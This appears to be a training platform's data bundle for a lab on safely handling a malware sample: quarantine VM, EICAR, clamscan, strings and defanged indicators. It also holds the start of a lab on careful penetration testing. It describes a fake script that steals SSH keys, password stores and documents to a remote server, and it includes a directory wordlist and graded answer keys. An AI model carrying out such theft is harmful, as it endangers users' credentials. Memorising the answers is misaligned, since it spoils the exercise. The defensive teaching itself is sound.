**locked** archive into the machine with `scp`, to `192.168.56.120`. Then pull the cable: `quarantine` must not even reach kestrel any more",type:"simulated_state",condition:"invm(quarantine, /home/learner/invoice-viewer.7z) && gone(/home/learner/samples/invoice-viewer.sh) && cannotreach(quarantine, host) && cannotreach(quarantine, internet) && vmup(quarantine)",see:{t:"The quarantine",id:"s-the-quarantine"},near:[{k:"if",cond:"exists(/home/learner/samples/invoice-viewer.sh)",html:"There is an unpacked copy on kestrel! Delete it, and bring only the locked archive into the machine."},{k:"if",cond:"exists(/home/learner/samples/learner@192.168.56.120)",html:"You have forgotten the colon at the end, so <code>scp</code> made a copy here under a strange name. Delete it, and try again with <code>:</code>."},{k:"if",cond:"!vmup(quarantine)",html:"It is switched off now. Start it again, and pull only the cable."},{k:"if",cond:"invm(quarantine, /home/learner/invoice-viewer.7z) && canreach(quarantine, host)",html:"The archive is inside, and the machine can still reach kestrel. Now <code>slipway controlvm quarantine setlinkstate1 off</code>."},{k:"if",cond:"noinvm(quarantine, /home/learner/invoice-viewer.7z) && cannotreach(quarantine, host)",html:"The cable is out already, so the archive cannot get in. Plug it in again with <code>setlinkstate1 on</code>, copy, and pull it."}],hints:["<code>scp FILE USER@ADDRESS:</code> copies over the network. The user is learner, the password is shellschool. Do not forget the colon.","The cable: in the window of the machine under Devices, Network. In the terminal, the word for <code>slipway controlvm</code> is <code>setlinkstate1</code>.","<code>scp invoice-viewer.7z learner@192.168.56.120:</code>, then <code>slipway controlvm quarantine setlinkstate1 off</code>"],learnHtml:"The host-only network leads only to kestrel, and only for this one moment. After the copy, the cable goes, and then the window is the only way in.",answer:{cmds:["scp invoice-viewer.7z learner@192.168.56.120:","slipway controlvm quarantine setlinkstate1 off"]},titleHtml:"Bring the <strong>locked</strong> archive into the machine with <code>scp</code>, to <code>192.168.56.120</code>. Then pull the cable: <code>quarantine</code> must not even reach kestrel any more"},{id:"unpack",title:"In the window of `quarantine`, unpack the archive",detail:"Slipway, quarantine, Show. The keyboard is the only way in now.",type:"simulated_state",condition:"invm(quarantine, /home/learner/invoice-viewer.sh) && cannotreach(quarantine, host)",see:{t:"The quarantine",id:"s-the-quarantine"},near:[{k:"if",cond:"exists(/home/learner/samples/invoice-viewer.sh)",html:"Wrong computer! This is kestrel. Delete the unpacked files here, and do it in the window of quarantine."},{k:"if",cond:"vmup(quarantine) && canreach(quarantine, host)",html:"The cable is still plugged in. Pull it first."}],hints:["Slipway: choose quarantine, then Show. Sign in if it asks you.","There, <code>ls</code> shows the archive. Unpack it with <code>7z x</code>.","In the window of quarantine: <code>7z x -pinfected invoice-viewer.7z</code>"],learnHtml:"Now the archive is where it can do no harm. The window of the machine is like a screen and a keyboard, more does not get through.",answer:{cmds:["[vmwin] 7z x -pinfected invoice-viewer.7z"]},titleHtml:"In the window of <code>quarantine</code>, unpack the archive",detailHtml:"Slipway, quarantine, Show. The keyboard is the only way in now."},{id:"kind",title:"There is also a `logo.png`. Stay in the window of `quarantine`, and ask `file` what it really is. Which kind of file? (three letters)",type:"answer_submitted",prompt:"Three letters",accept:["ELF","ELF 64-bit","/^ELF\\b/i"],see:{t:"Looking without starting",id:"s-looking-without-starting"},near:[{k:"ans",v:"PNG",html:"So says the name. What does <code>file</code> say?"},{k:"ans",v:"data",html:"Ask <code>file logo.png</code> in the window of quarantine, not on kestrel."},{k:"ans",v:"exe",html:"That is the ending for programs on Windows. What are the first three letters of the answer of <code>file</code>?"}],hints:["In the window of quarantine: <code>ls</code>, then <code>file logo.png</code>.","A real picture would begin with the letters PNG. This one begins with the sign of programs for Linux.","It is an <strong>ELF</strong> file: a program."],learnHtml:"The ending of a name is only a part of the name. <code>file</code> looks at the first bytes instead, and there every kind of file has its own sign.",answer:{v:"ELF"},titleHtml:"There is also a <code>logo.png</code>. Stay in the window of <code>quarantine</code>, and ask <code>file</code> what it really is. Which kind of file? (three letters)"},{id:"texts",title:"A program like this cannot be read like a script. But `strings` prints every readable text in it. With which server does it want to talk?",type:"answer_submitted",prompt:"Name of the server",accept:["files.paper-gull.example","http://files.paper-gull.example","paper-gull.example"],see:{t:"Looking without starting",id:"s-looking-without-starting"},near:[{k:"ans",v:"203.0.113.99",html:"That one stands in the script. What do you find in <code>logo.png</code>?"},{k:"ans",v:"PaperGull/2",html:"That is the name with which it introduces itself. That is a good indicator, too. But which server?"}],hints:["<code>strings</code> prints all texts with four or more characters.","In the window of quarantine: <code>strings logo.png</code>. Look for the line that begins with Host.","It wants to talk to <strong>files.paper-gull.example</strong>."],learnHtml:"Even a finished program keeps its texts: addresses, paths, messages. The author needs them, so he cannot leave them out. He can hide them, and many do.",answer:{v:"files.paper-gull.example"},titleHtml:"A program like this cannot be read like a script. But <code>strings</code> prints every readable text in it. With which server does it want to talk?"},{id:"tell",title:"Now read the script `invoice-viewer.sh` in the window. Then write `result.md` on kestrel for the client: **both** servers, defanged, so that nobody can click on them, and what the script wants to steal",detail:"For example `hxxp://192[.]0[.]2[.]1/` and `www.shop[.]example`.",type:"simulated_state",condition:"has(/home/learner/samples/result.md, /203\\[\\.\\]0(\\[\\.\\]|\\.)113(\\[\\.\\]|\\.)99/) && has(/home/learner/samples/result.md, /paper-gull\\[\\.\\]example/) && has(/home/learner/samples/result.md, /\\.ssh|\\.password-store|keys|password/i) && !has(/home/learner/samples/result.md, /203\\.0\\.113\\.99|paper-gull\\.example/)",see:{t:"Passing it on",id:"s-passing-it-on"},near:[{k:"if",cond:"has(/home/learner/samples/result.md, /203\\.0\\.113\\.99|paper-gull\\.example/)",html:"One address is still live. Write it with brackets: <code>203[.]0[.]113[.]99</code> and <code>paper-gull[.]example</code>."},{k:"if",cond:"has(/home/learner/samples/result.md, /203\\[\\.\\]0/) && !has(/home/learner/samples/result.md, /paper-gull/)",html:"One server is there. The second one is in <code>logo.png</code>."},{k:"if",cond:"has(/home/learner/samples/result.md, /paper-gull\\[\\.\\]/) && !has(/home/learner/samples/result.md, /203/)",html:"One server is there. The second one is in the script."},{k:"if",cond:"has(/home/learner/samples/result.md, /203\\[\\.\\]0/) && has(/home/learner/samples/result.md, /paper-gull\\[\\.\\]/)",html:"Both are safe now. Say also what the script wants to steal."},{k:"cmd",re:"^(bash|sh|\\.\\/)\\s*\\S*invoice-viewer\\.sh",fl:"",html:"You have started it. In this lab it only prints two sentences. Think of what it could have been."}],hints:["<code>cat invoice-viewer.sh</code> in the window: a server with four numbers, three folders that it wants, and <code>~/.config/autostart</code> for the next login.","Put brackets around the points: <code>203[.]0[.]113[.]99</code> and <code>files.paper-gull[.]example</code>. Name what it wants: SSH keys, the password store, the documents.","<code>echo &#39;Sends ~/.ssh, ~/.password-store and ~/Documents to hxxp://203[.]0[.]113[.]99/gate/upload. The false logo.png talks to files.paper-gull[.]example&#39; &gt; result.md</code>"],learnHtml:"In module 7 you looked for the server and the place of the next start. Now the client needs to hear it, in a form that his mail program does not turn into links. More indicators mean more chances to find it.",answer:{cmds:["[vmwin] cat invoice-viewer.sh","echo 'Paper Gull: invoice-viewer.sh sends ~/.ssh, ~/.password-store and ~/Documents to hxxp://203[.]0[.]113[.]99/gate/upload, and starts again from ~/.config/autostart. The false logo.png is a program and talks to files.paper-gull[.]example' > result.md"]},titleHtml:"Now read the script <code>invoice-viewer.sh</code> in the window. Then write <code>result.md</code> on kestrel for the client: <strong>both</strong> servers, defanged, so that nobody can click on them, and what the script wants to steal",detailHtml:"For example <code>hxxp://192[.]0[.]2[.]1/</code> and <code>www.shop[.]example</code>."},{id:"sign",title:"Make a signature of your own for the archive, `own.hsb`, and let `clamscan` find it with `-d`",type:"simulated_state",condition:"said(/clamscan .*-d ?\\S*own\\.hsb/, /invoice-viewer\\.7z\\S* FOUND/)",see:{t:"Testing the scanner",id:"s-testing-the-scanner"},near:[{k:"if",cond:"exists(/home/learner/samples/own.hsb)",html:"The signature is written. Now <code>clamscan -d own.hsb .</code>, with the point for this folder."},{k:"cmd",re:"^clamscan \\.$",fl:"",html:"That uses the normal list, which does not know this file. Add <code>-d own.hsb</code>."}],hints:["<code>sigtool --sha256 FILE</code> prints a line that <code>clamscan</code> understands. Save it as <code>own.hsb</code>.","<code>clamscan -d own.hsb</code> uses only your list.","<code>sigtool --sha256 invoice-viewer.7z &gt; own.hsb</code>, then <code>clamscan -d own.hsb .</code>"],learnHtml:"Your scanner did not know this file. Now you teach it. With this one line, the client can search all his computers.",answer:{cmds:["sigtool --sha256 invoice-viewer.7z > own.hsb","clamscan -d own.hsb ."]},titleHtml:"Make a signature of your own for the archive, <code>own.hsb</code>, and let <code>clamscan</code> find it with <code>-d</code>"},{id:"reset",title:"Throw everything away: bring `quarantine` back to `empty`",type:"simulated_state",after:"tell",condition:"oncurrent(quarantine, empty) && noinvm(quarantine, /home/learner/invoice-viewer.sh) && noinvm(quarantine, /home/learner/invoice-viewer.7z)",see:{t:"The quarantine",id:"s-the-quarantine"},near:[{k:"if",cond:"vmup(quarantine) && invm(quarantine, /home/learner/invoice-viewer.sh)",html:"It is still running. Switch it off, then restore the snapshot."}],hints:["Power it off, restore the snapshot, done, as in lab 3.","<code>slipway controlvm quarantine poweroff</code>, then <code>slipway snapshot quarantine restore empty</code>"],learnHtml:"You do not clean such a machine. You throw it away. Whatever you have overlooked is gone as well.",answer:{cmds:["slipway controlvm quarantine poweroff","slipway snapshot quarantine restore empty"]},titleHtml:"Throw everything away: bring <code>quarantine</code> back to <code>empty</code>"}],flags:[],quiz:[{id:"q1",prompt:"What is the EICAR file?",options:["A small virus from the 1990s that does little harm on modern computers","A harmless text that every virus scanner reports, for tests","A list of all known viruses"],correct:1,explanation:"68 characters that everybody has agreed on. So you never need real malware to test an alarm.",promptHtml:"What is the EICAR file?",optionsHtml:["A small virus from the 1990s that does little harm on modern computers","A harmless text that every virus scanner reports, for tests","A list of all known viruses"],explHtml:"68 characters that everybody has agreed on. So you never need real malware to test an alarm."},{id:"q2",prompt:"Everybody knows the password `infected`. What is it good for, then?",options:["Nobody can start the file by accident, and filters leave it alone","It keeps the content secret from the attacker","Nothing, it is an old mistake that nobody has corrected in all these years"],correct:0,explanation:"It is a safety catch, not a secret. If the file contains data of the client, choose a real password.",promptHtml:"Everybody knows the password <code>infected</code>. What is it good for, then?",optionsHtml:["Nobody can start the file by accident, and filters leave it alone","It keeps the content secret from the attacker","Nothing, it is an old mistake that nobody has corrected in all these years"],explHtml:"It is a safety catch, not a secret. If the file contains data of the client, choose a real password."},{id:"q3",prompt:"A scanner says OK for an encrypted archive. What does that mean?",options:["It could not look inside, and did not find anything outside","The files in it are clean, because the scanner knows this common password","The password was wrong"],correct:0,explanation:"That is why attackers like to send locked archives with the password in the mail. Many firms stop such mails.",promptHtml:"A scanner says OK for an encrypted archive. What does that mean?",optionsHtml:["It could not look inside, and did not find anything outside","The files in it are clean, because the scanner knows this common password","The password was wrong"],explHtml:"That is why attackers like to send locked archives with the password in the mail. Many firms stop such mails."},{id:"q4",prompt:"Why do you write `203[.]0[.]113[.]99`?",options:["Because brackets hide it from the attacker","It is the new way to write addresses, so that they fit together with IPv6 in one list","So that no program makes a link out of it, and nobody visits it by accident"],correct:2,explanation:"A visit could infect somebody, and it would tell the attacker that you are looking. The word for it is defanging.",promptHtml:"Why do you write <code>203[.]0[.]113[.]99</code>?",optionsHtml:["Because brackets hide it from the attacker","It is the new way to write addresses, so that they fit together with IPv6 in one list","So that no program makes a link out of it, and nobody visits it by accident"],explHtml:"A visit could infect somebody, and it would tell the attacker that you are looking. The word for it is defanging."},{id:"q5",prompt:"You upload an unknown file of a client to a public scanning service. What can go wrong?",options:["Others can download it, with everything inside, and the attacker may notice","The service may repair the file, and then the evidence is changed for ever","The service is slower than your own scanner"],correct:0,explanation:"Search for the hash first, that gives nothing away. Upload only what you may give to the whole world.",promptHtml:"You upload an unknown file of a client to a public scanning service. What can go wrong?",optionsHtml:["Others can download it, with everything inside, and the attacker may notice","The service may repair the file, and then the evidence is changed for ever","The service is slower than your own scanner"],explHtml:"Search for the hash first, that gives nothing away. Upload only what you may give to the whole world."}],groups:[{title:"Is the alarm working?",checks:["eicar","clam","blind"]},{title:"Receive",checks:["list","log","known"]},{title:"The quarantine",checks:["room","bring","unpack"]},{title:"Look and tell",checks:["kind","texts","tell","sign","reset"]}],walk:`<ol>
<li><code>sha256sum test/eicar.com</code>.</li>
<li><code>clamscan test</code>.</li>
<li><code>clamscan --alert-encrypted=yes invoice-viewer.7z</code>.</li>
<li><code>7z l -pinfected invoice-viewer.7z</code>.</li>
<li>One line for <code>LOG.md</code>.</li>
<li>Search the hash in <code>known.txt</code>.</li>
<li>Close all bridges of <code>quarantine</code>, start it, snapshot <code>empty</code>.</li>
<li><code>scp</code> the locked archive into it, then pull the cable.</li>
<li>Unpack in the window of the machine.</li>
<li><code>file logo.png</code>.</li>
<li><code>strings logo.png</code>.</li>
<li>Read the script, then <code>result.md</code> with two defanged servers.</li>
<li><code>sigtool</code> and <code>clamscan -d</code>.</li>
<li>Power off, restore <code>empty</code>.</li>
</ol>
`,lessonHtml:`<p>Sooner or later, somebody sends you a file and asks: is that dangerous? People who analyse malware for a living have a whole track of its own for that. This lab teaches what comes before, and what everybody in security needs: how to receive, store, look at and pass on such a file, without becoming its next victim.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to transport a sample so that nobody starts it by accident</li>
<li>How to test a virus scanner without any malware</li>
<li>How to prepare a machine without a way out, and in which order</li>
<li>How to pass on the result safely</li>
</ul>
<h2 id="s-three-rules">Three rules</h2>
<ol>
<li><strong>Never on your own computer.</strong> Not &quot;only quickly&quot;. A file is opened in a machine that you can throw away. Hashing and writing it down happen on your computer. Everything that opens the file, and that includes unpacking, belongs into the quarantine. Listing a locked archive and scanning it are a small risk, because these programs have holes, too. Many teams accept it on a patched computer. If the sample is truly dangerous, do that inside as well.</li>
<li><strong>Read before you run.</strong> Most questions can be answered without starting anything. Starting is a job for specialists with a prepared lab.</li>
<li><strong>Write it down.</strong> What, from whom, when, with which hash. Next month the same file comes from another client, and you will know it.</li>
</ol>
<p>This lab contains <strong>no malware</strong>. The sample is a text written for training. The harmful lines are only words in a variable.</p>
<h2 id="s-the-locked-archive">The locked archive</h2>
<p>Samples travel in an archive with the password <strong><code>infected</code></strong>. That is a convention all over the world, and everybody knows the word. It is a safety catch, not a secret:</p>
<ul>
<li>a double click does not start anything</li>
<li>mail filters and virus scanners on the way do not delete or change the file</li>
<li>the ending of the file no longer invites anybody to open it</li>
</ul>
<pre><code class="language-bash">7z a -pinfected -mhe=on sample.7z sample.bin     # pack
7z l -pinfected sample.7z                        # list
7z x -pinfected sample.7z                        # unpack, only in the quarantine
</code></pre>
<p>Between <code>-p</code> and the password there is no space. <code>-mhe=on</code> hides the <strong>names</strong> of the files, too. A ZIP archive always shows the names, even with a password. If the file contains data of a client, choose a real password and send it another way.</p>
<h2 id="s-testing-the-scanner">Testing the scanner</h2>
<p>How do you know that a virus scanner works? In the 1990s, EICAR and the makers of scanners agreed on a <strong>test file</strong>: 68 characters that do nothing, and that every scanner must report. Its SHA-256 always begins with <code>275a021b</code>. Use it to test alarms, mail filters and backups. Never use real malware for that.</p>
<p><code>clamscan</code> is the scanner of ClamAV, a free program:</p>
<pre><code class="language-bash">clamscan -r folder                         # with all folders inside
clamscan --alert-encrypted=yes file.7z     # report what it cannot look into
</code></pre>
<p>A scanner knows what somebody has already seen. &quot;OK&quot; means: not known. For an archive with a password it even means: I could not look inside. With the option, it at least says so.</p>
<p>You can teach it a file yourself. A signature with a hash is one line:</p>
<pre><code class="language-bash">sigtool --sha256 sample.7z &gt; own.hsb
clamscan -d own.hsb -r /home
</code></pre>
<p>This finds exactly this file and no other: one changed character, and the hash is a new one.</p>
<h2 id="s-the-quarantine">The quarantine</h2>
<p>You built such a machine in module 7, lab 2, and there you also let the sample run. Here nothing is started, and the machine is built <strong>before</strong> the file arrives. Every bridge has to go:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Bridge</th>
<th>Why it is dangerous</th>
</tr>
</thead>
<tbody><tr>
<td>Network</td>
<td>the program can send data, fetch orders, and look at other computers</td>
</tr>
<tr>
<td>Shared folder</td>
<td>it can read and encrypt the files of the host</td>
</tr>
<tr>
<td>Shared clipboard</td>
<td>it can read what you have just copied, for example a password</td>
</tr>
<tr>
<td>Your accounts</td>
<td>the machine must not know any password, key or mail account of yours</td>
</tr>
</tbody></table></div>
<p>The order is important:</p>
<ol>
<li>Off: host-only network, no shared folder, no clipboard.</li>
<li>Start it, and take the snapshot <code>empty</code>.</li>
<li>Bring the <strong>locked</strong> archive in, over the host-only network.</li>
<li><strong>Pull the cable.</strong> <code>slipway controlvm quarantine setlinkstate1 off</code></li>
<li>Only now unpack, in the window of the machine.</li>
<li>At the end: back to the snapshot. Nothing comes out of the machine except what you typed yourself.</li>
</ol>
<p>A virtual machine is a strong wall, but not a perfect one. Keep the hypervisor up to date, and do not use the computer with the data of your clients for truly dangerous samples.</p>
<h2 id="s-looking-without-starting">Looking without starting</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Question</th>
</tr>
</thead>
<tbody><tr>
<td><code>file sample</code></td>
<td>What is it really? The ending of a name proves nothing</td>
</tr>
<tr>
<td><code>sha256sum sample</code></td>
<td>Is it known? You can search for the hash without giving anything away</td>
</tr>
<tr>
<td><code>strings sample</code></td>
<td>Which readable texts are in it: addresses, paths, messages?</td>
</tr>
<tr>
<td><code>less sample</code></td>
<td>For scripts: read them</td>
</tr>
</tbody></table></div>
<p><code>file</code> looks at the first bytes. A picture begins with <code>PNG</code>, a program for Linux with <code>ELF</code>, one for Windows with <code>MZ</code>, a 7-Zip archive with <code>7z</code>. A program with the ending <code>.png</code> has something to hide.</p>
<p><code>strings</code> works with every kind of file. Finished programs have thousands of lines, so search in them: <code>strings -n 8 sample | grep -iE &#39;http|host|/tmp|agent&#39;</code>. If a program shows hardly any text at all, it is probably packed, and that is a hint as well. More belongs into the track Malware Analysis.</p>
<p>Look for: an address on the internet, paths to keys and passwords, places from which programs start by themselves (on Linux <code>~/.config/autostart</code>, <code>~/.bashrc</code>, cron, systemd), and a friendly message that hides all that.</p>
<p><strong>Public scanning services</strong> on the internet check a file with many scanners. Whatever you upload there can be downloaded by other customers, and an attacker can watch for his own file. Search for the hash first. Upload only what the whole world may have.</p>
<h2 id="s-passing-it-on">Passing it on</h2>
<p>Your report goes through mail programs that turn every address into a link. So addresses are <strong>defanged</strong>:</p>
<pre><code>http://203.0.113.99/gate   -&gt;   hxxp://203[.]0[.]113[.]99/gate
</code></pre>
<p>A good short report has: what was it, how did it come, what does it want, how do you recognise it (addresses, paths, hashes, called <strong>indicators</strong>), and what should the client do now.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.eicar.org/download-anti-malware-testfile/" target="_blank" rel="noopener noreferrer">EICAR, the anti-malware test file</a></li>
<li><a href="https://docs.clamav.net/" target="_blank" rel="noopener noreferrer">ClamAV documentation</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/83/r1/final" target="_blank" rel="noopener noreferrer">NIST SP 800-83 Rev. 1, Guide to Malware Incident Prevention and Handling</a></li>
<li><a href="https://attack.mitre.org/techniques/T1547/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1547, starting again at every login</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"13-during-a-test",title:"Clean work during a test",summary:"Come from the right address, ask at a speed that the target can bear, notice when it suffers, stop, tell the client, and leave a log that explains everything.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["vpn","wireguard","rate limit","source address","monitoring","communication","logging"],objectives:["Send your traffic through the agreed address and prove it","Choose a speed that does no harm","Notice trouble and stop in time","Write a message that helps the client"],standards:{nist:["SP 800-115"],mitre_attack:["T1595.003","T1499"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["crypto","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/northpier",apps:["terminal","gauge","casedesk","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Helen Carter",body:"The test of Northpier begins today, and you are working from home. Their firewall lets in only one address. The rules are in rules.txt. Set up your way out first, then begin gently. Their monitoring is open for us, so watch it.",icon:"gauge"},toolbox:{system:{tidescan:"2.3.1",keel:"1.4.2"},range:{home:"203.0.113.87",whoami:"ip.saltmarsh.example",whoip:"192.0.2.80",targets:[{host:"stage.northpier.example",ip:"198.51.100.80",name:"Test system, a strong server",allow:["198.51.100.40"],soft:60,hard:140,ports:{"22":"ssh","443":"https"},pages:{"/":200,"/login":200,"/timetable":200,"/office":403,"/status":200,"/backup":403}},{host:"shop.northpier.example",ip:"198.51.100.81",name:"Test shop, an old and small server",allow:["198.51.100.40"],soft:8,hard:14,pace:900,bears:150,ports:{"443":"https"},pages:{"/":200,"/cart":200,"/tickets":200,"/account":302}}]},decks:[{id:"stop",title:"On your side",head:"Seven moments that the client does not see",intro:"The dangers of module 25 were on the side of the client. These are on yours. What do you do?",choices:["Go on, and write it down","Stop, and repair it first","Stop, and call Helen"],cards:[{id:"drop",text:"In the middle of a scan, the tunnel is gone for ten seconds. The scan has gone on, over your line at home.",a:"Stop, and repair it first",no:"The firewall of the client has seen a stranger, or let nothing through and spoiled your results. Tunnel up, `preflight.sh`, and the ten seconds go into the log.",why:"A kill switch would have stopped it for you. The ten seconds go into the log."},{id:"lunch",text:"After lunch, `ip.saltmarsh.example` shows 203.0.113.87.",a:"Stop, and repair it first",no:"That is your address at home. The laptop was asleep, and the tunnel did not come back.",why:"This is why `preflight.sh` runs before every start, not only in the morning."},{id:"two",text:"Simon has started a second scan against the same host. Each of you stays below the limit.",a:"Stop, and repair it first",no:"Two times 20 is 40, and the limit is 30. It counts for the firm, not for the person.",why:"Agree on it: one after the other, or half the speed for each."},{id:"blind",text:"The monitoring of the client does not load any more. Your scan is running at 25 in a second.",a:"Stop, and repair it first",no:"You are driving without a view. Perhaps only the page is down, perhaps the server, because of you.",why:"First see again, or measure with `curl` yourself. Then go on, slower."},{id:"agent",text:"You notice that the first 200 requests had no word about Saltmarsh in the User-Agent. The address was right, and the speed too.",a:"Go on, and write it down",no:"The scan did no harm, and the address was agreed. Correct the option, and tell the client the time, so that he can find these lines.",why:"Correct it, note the time, and tell the client in the next message."},{id:"slow",text:"The answers of the server take 90 ms instead of 40. No errors. You are within the limit.",a:"Go on, and write it down",no:"A little slower is normal while somebody asks. Watch it, and be ready to stop.",why:"Watch it. If it gets worse, slow down."},{id:"other",text:"In your log stand 40 requests to 198.51.100.18. In the scope stands 198.51.100.81.",a:"Stop, and call Helen",no:"Two digits changed places, and a system of somebody else was hit. Your own firm must know it first, and decides who tells the other one.",why:"Say it at once and completely. And let `guard` from lab 1 check the address next time."}]}]},files:[{path:"/home/learner/northpier/rules.txt",age:1,content:`Rules of the test, Northpier Ferries
===================================
Systems:    stage.northpier.example (198.51.100.80)
            shop.northpier.example  (198.51.100.81)
Our address: 198.51.100.40 (VPN of Saltmarsh). Nothing else gets through.
Time:       Monday to Friday, 08:00 to 18:00 UTC
Speed:      30 requests in a second at most, less if the server suffers
Say who you are: User-Agent with the word Saltmarsh and an address
In trouble: 07700 900 155, J. Whitfield
`},{path:"/home/learner/northpier/words.txt",age:1,content:`admin03
api_b
test_x
reports03
cart_a
private-01
manifest_old
shop-new
staticv2
static
staffa
css01
timetable
files-old
assets_2026
js_x
newsb
tides_new
timetable_x
backup
map_old
calendar_a
tides
testlist
contactv2
apinew
assetsnew
pilot_old
datav1
account-02
js-03
css_v2
backup03
account
cranes_v2
cart-test
settings-old
shop
css_test
invoices-x
data2024
news-old
berths
office-2026
map_test
cart_v2
ferry
quayv1
office_page
static-test
images2026
private_2026
invoicesv1
api_v1
tmplist
js2026
files_03
exportb
test_2026
timetable-2025
api-new
map-page
files-v1
ferry_01
static-v2
cranes-x
private_x
search_new
oldnew
calendar
bookingsnew
loginv1
help
staff
ferry_02
shop_02
invoices-old
admin_v2
aboutb
profile-2025
cranes_old
private-old
aboutold
settings_old
shop-2026
cranes-2024
api01
old_list
cranes-old
cranes02
js02
search-list
map2025
news_v1
login-02
docs
profile
ferryx
profile_2026
images
ordersb
test03
bookings-03
old
calendar-02
search_list
office_v2
pilot-2024
pilotlist
about-2026
js
account-01
assets-page
account_list
accountnew
css_01
news_a
filesnew
tickets_03
orders_new
ferry_x
tickets_2025
search-v2
test2025
ferry-old
search2024
calendarv1
calendar2024
data_test
admin-new
docs_v2
ferry_new
api-03
healthlist
orders_2025
invoices
images-2024
old-2025
depots_test
reports
files_01
status_page
tidesx
cart_2025
images_b
customs_01
search_01
newv2
depots_page
calendar2026
bookings
login
data
files
manifest-a
schedule02
invoices-b
pilot2025
tickets_a
staff-a
calendar-2025
data_new
tmp
profile-new
account_2026
test2026
contactv1
new-v2
health
search-2026
invoices2024
test
admin-v2
export
contact-2026
tmp-03
help-x
tmp_list
test_03
tickets
upload
api_list
cart-03
data01
shop_a
map
cranes
status-v2
schedule
reports02
manifest-new
test-01
admin_new
customs-list
api-2025
quay_list
office-03
tickets_new
depots
old_2026
users-2026
profilelist
tmp-2024
news-a
settings
assets
tickets_list
office
private_2024
berths-03
ferry_2026
tmp_a
status2024
ordersv1
reports-old
intranet
staff-list
images02
news_02
account_x
tides-new
carttest
api_02
customs-2025
map-a
mail
account-2026
privatev1
tides_2024
office-01
account-list
timetable-new
about-page
login-01
new
search_03
new_v2
health-v2
docsx
mailpage
login2024
search
office2025
backup_x
shop_2026
contact
status_v2
users_x
help03
aboutpage
bookings_02
carta
mailv2
quay-03
static-page
intranet-list
backup01
imagesx
statusb
new-2024
static-2026
schedule_2026
css
private
tmp-test
testv1
users-list
pilot-02
schedule_01
search-page
static-2024
login-2026
status-list
contactb
export-2025
private02
help02
files-v2
admin-2026
profile_new
reports_01
cssold
account_v2
bookings_01
exportlist
pilot_v1
tmp-page
news-02
assets_x
news
assetsx
test-page
data-03
backup-v1
old-03
private-x
static-01
backup-01
quay_03
admin-page
office_2024
bookings-b
tides-2025
reports-2024
invoices01
js_test
upload2024
admin
shop_x
help_03
upload-old
helptest
contact_page
users_2026
fileslist
cranes_b
docs2026
customs01
help-test
bookings_test
filesold
data-list
new_01
tides-v2
health-v1
images_old
berths_new
tides01
export2026
searchv1
static03
api
office_2025
css2024
ferry_v2
ordersnew
exporttest
map_v1
tmp2025
tmp2026
customs
mail-2025
timetable_v2
about-old
shop03
tides-b
orders_v2
cssa
docs-2024
profileb
manifesttest
statuspage
test-2025
bookings_list
staffv2
usersnew
staticv1
newsnew
schedulenew
berths_old
admina
berths-2025
cart-x
tmp_2024
customs-x
tides03
mail2024
quay-2025
admin_03
accountv2
orders-b
depots-2024
cart-list
js_new
ferrypage
old2026
users
orders01
quay
about01
css_2025
about
intranet02
privatex
orders
timetable-01
new01
oldv1
statusx
quay-x
privateold
status
backup_2025
help2025
settings-list
calendar_2026
health01
admin-v1
calendar_test
schedule_2024
search_2024
cart
manifesta
orders-new
data_2025
news_2024
timetable02
tmpv2
api-2024
cssv2
cartx
login_2026
pilot
news-test
manifest
images01
depots_02
js-v1
ferry_a
contact_01
`},{path:"/home/learner/northpier/logs",dir:!0},{path:"/etc/wireguard",dir:!0,owner:"root",mode:"700"},{path:"/etc/wireguard/northpier.conf",owner:"root",mode:"600",age:1,content:`[Interface]
# learner, kestrel
PrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=
Address = 10.66.0.7/32

[Peer]
# vpn.saltmarsh.example
PublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=
Endpoint = 198.51.100.40:51820
AllowedIPs = 10.66.0.0/24
PersistentKeepalive = 25
`}]},checks:[{id:"rate",title:"Read `rules.txt`. How many requests in a second are allowed at most?",type:"answer_submitted",prompt:"Number",accept:["30"],see:{t:"Speed",id:"s-speed"},near:[],hints:["<code>cat rules.txt</code>","Look at the line Speed.","<strong>30</strong> requests in a second at most. And there is a second half of the sentence that will matter soon."],learnHtml:"The rules are short, and each line has a reason. Read them completely before every test, also when you know the client well.",answer:{v:"30"},titleHtml:"Read <code>rules.txt</code>. How many requests in a second are allowed at most?"},{id:"home",title:"From which address do you reach the internet at the moment? Ask `https://ip.saltmarsh.example`",type:"answer_submitted",prompt:"Address",accept:["203.0.113.87"],see:{t:"The right address",id:"s-the-right-address"},near:[{k:"ans",v:"10.30.2.23",html:"That is your address inside of your own network. The world sees another one."},{k:"ans",v:"198.51.100.40",html:"That is where you want to be. Ask what it is now."}],hints:["Your firm has a small page that only prints your address. <code>curl -s</code> reads it.","<code>curl -s https://ip.saltmarsh.example</code>","It is <strong>203.0.113.87</strong>."],learnHtml:"You sit at home. For the rest of the world, you have the address of your line at home, and the firewall of the client does not know it.",answer:{v:"203.0.113.87"},titleHtml:"From which address do you reach the internet at the moment? Ask <code>https://ip.saltmarsh.example</code>"},{id:"up",title:"The firewall of the client would block that. Switch on the tunnel `northpier`",type:"simulated_state",condition:"wgup(northpier)",see:{t:"The right address",id:"s-the-right-address"},near:[{k:"cmd",re:"^wg-quick",fl:"",html:"&quot;must be run as root&quot;: put <code>sudo</code> in front."},{k:"cmd",re:"wg-quick up wg0",fl:"",html:"The file is called <code>northpier.conf</code>, so the tunnel is called <code>northpier</code>."},{k:"if",cond:"tried(/tidescan/)",html:"Not yet. First the tunnel, then the proof, then the scan."}],hints:["The command is <code>wg-quick up</code>, and it needs the rights of root.","<code>sudo wg-quick up northpier</code>"],learnHtml:"<strong>WireGuard</strong> builds a tunnel to your firm. The file with the settings is ready, and its name is the name of the tunnel.",answer:{cmds:["sudo wg-quick up northpier"]},titleHtml:"The firewall of the client would block that. Switch on the 